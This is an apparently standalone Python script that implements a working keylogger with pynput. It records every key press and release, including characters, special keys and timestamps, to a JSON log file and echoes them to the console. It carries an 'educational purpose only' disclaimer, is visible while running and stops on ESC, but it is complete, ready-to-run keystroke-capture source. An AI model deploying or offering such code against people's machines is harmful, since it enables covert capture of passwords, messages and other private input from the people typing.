import pynput
from pynput.keyboard import Key, Listener
import logging
import os
import time
import threading
from datetime import datetime
import json
import sys


class AdvancedKeylogger:
    def __init__(self, log_directory="logs"):
        self.log_directory = log_directory
        self.is_logging = False
        self.start_time = None
        
        # Create logs directory if it doesn't exist
        if not os.path.exists(self.log_directory):
            os.makedirs(self.log_directory)
        
        # Create log file with timestamp
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        self.log_file = os.path.join(self.log_directory, f"advanced_keylog_{timestamp}.json")
        
        # Initialize logging
        self.setup_logging()
        
    def setup_logging(self):
        """Setup both file and console logging"""
        # Configure file handler for detailed logging
        self.file_handler = logging.FileHandler(self.log_file, mode='a')
        formatter = logging.Formatter('%(asctime)s - %(levelname)s - %(message)s')
        self.file_handler.setFormatter(formatter)
        
        # Get logger and add handler
        self.logger = logging.getLogger('AdvancedKeylogger')
        self.logger.setLevel(logging.INFO)
        self.logger.addHandler(self.file_handler)
        
    def format_key_event(self, key, event_type):
        """Format key event for logging"""
        timestamp = datetime.now().isoformat()
        
        try:
            key_char = key.char
            key_info = {
                "timestamp": timestamp,
                "event_type": event_type,
                "key_type": "alphanumeric",
                "key_value": key_char,
                "special_name": None
            }
        except AttributeError:
            # Handle special keys
            special_keys_map = {
                Key.space: "SPACE",
                Key.enter: "ENTER", 
                Key.tab: "TAB",
                Key.backspace: "BACKSPACE",
                Key.esc: "ESCAPE",
                Key.shift: "SHIFT",
                Key.ctrl_l: "LEFT_CTRL",
                Key.ctrl_r: "RIGHT_CTRL",
                Key.alt_l: "LEFT_ALT",
                Key.alt_r: "RIGHT_ALT",
                Key.cmd: "WINDOWS_KEY",
                Key.caps_lock: "CAPS_LOCK",
                Key.num_lock: "NUM_LOCK",
                Key.scroll_lock: "SCROLL_LOCK",
                Key.insert: "INSERT",
                Key.delete: "DELETE",
                Key.home: "HOME",
                Key.end: "END",
                Key.page_up: "PAGE_UP",
                Key.page_down: "PAGE_DOWN",
                Key.up: "ARROW_UP",
                Key.down: "ARROW_DOWN",
                Key.left: "ARROW_LEFT",
                Key.right: "ARROW_RIGHT",
                Key.f1: "F1", Key.f2: "F2", Key.f3: "F3", Key.f4: "F4",
                Key.f5: "F5", Key.f6: "F6", Key.f7: "F7", Key.f8: "F8",
                Key.f9: "F9", Key.f10: "F10", Key.f11: "F11", Key.f12: "F12"
            }
            
            special_name = special_keys_map.get(key, str(key))
            key_info = {
                "timestamp": timestamp,
                "event_type": event_type,
                "key_type": "special",
                "key_value": None,
                "special_name": special_name
            }
        
        return key_info
    
    def on_press(self, key):
        """Handle key press events"""
        if not self.is_logging:
            return
            
        key_info = self.format_key_event(key, "PRESS")
        
        # Log to file
        self.logger.info(json.dumps(key_info))
        
        # Print to console (optional - can be disabled)
        if key_info["key_type"] == "alphanumeric":
            print(f"[{key_info['timestamp']}] Key '{key_info['key_value']}' pressed")
        else:
            print(f"[{key_info['timestamp']}] {key_info['special_name']} pressed")
    
    def on_release(self, key):
        """Handle key release events"""
        if not self.is_logging:
            return
            
        # Stop if ESC is pressed
        if key == Key.esc:
            print("\nStopping keylogger...")
            self.stop()
            return False
            
        key_info = self.format_key_event(key, "RELEASE")
        
        # Log to file
        self.logger.info(json.dumps(key_info))
        
        # Print to console (optional)
        if key_info["key_type"] == "alphanumeric":
            print(f"[{key_info['timestamp']}] Key '{key_info['key_value']}' released")
        else:
            print(f"[{key_info['timestamp']}] {key_info['special_name']} released")
    
    def start(self):
        """Start the keylogger"""
        self.is_logging = True
        self.start_time = time.time()
        print(f"Advanced Keylogger started. Logging to: {self.log_file}")
        print("Press ESC to stop the keylogger.")
        print("-" * 50)
        
        # Start listening to keyboard events
        with Listener(on_press=self.on_press, on_release=self.on_release) as listener:
            listener.join()
    
    def stop(self):
        """Stop the keylogger"""
        self.is_logging = False
        duration = time.time() - self.start_time if self.start_time else 0
        print(f"Keylogger stopped. Session duration: {duration:.2f} seconds")
        
        # Close the file handler
        self.logger.removeHandler(self.file_handler)
        self.file_handler.close()


def main():
    print("Advanced Keylogger - Educational Purpose Only")
    print("=" * 50)
    print("LEGAL DISCLAIMER: This tool is for educational and ethical")
    print("security research purposes only. Use responsibly and in")
    print("accordance with all applicable laws.\n")
    
    keylogger = AdvancedKeylogger()
    try:
        keylogger.start()
    except KeyboardInterrupt:
        print("\nKeylogger interrupted by user.")
        keylogger.stop()
    except Exception as e:
        print(f"An error occurred: {str(e)}")
        keylogger.stop()


if __name__ == "__main__":
    main()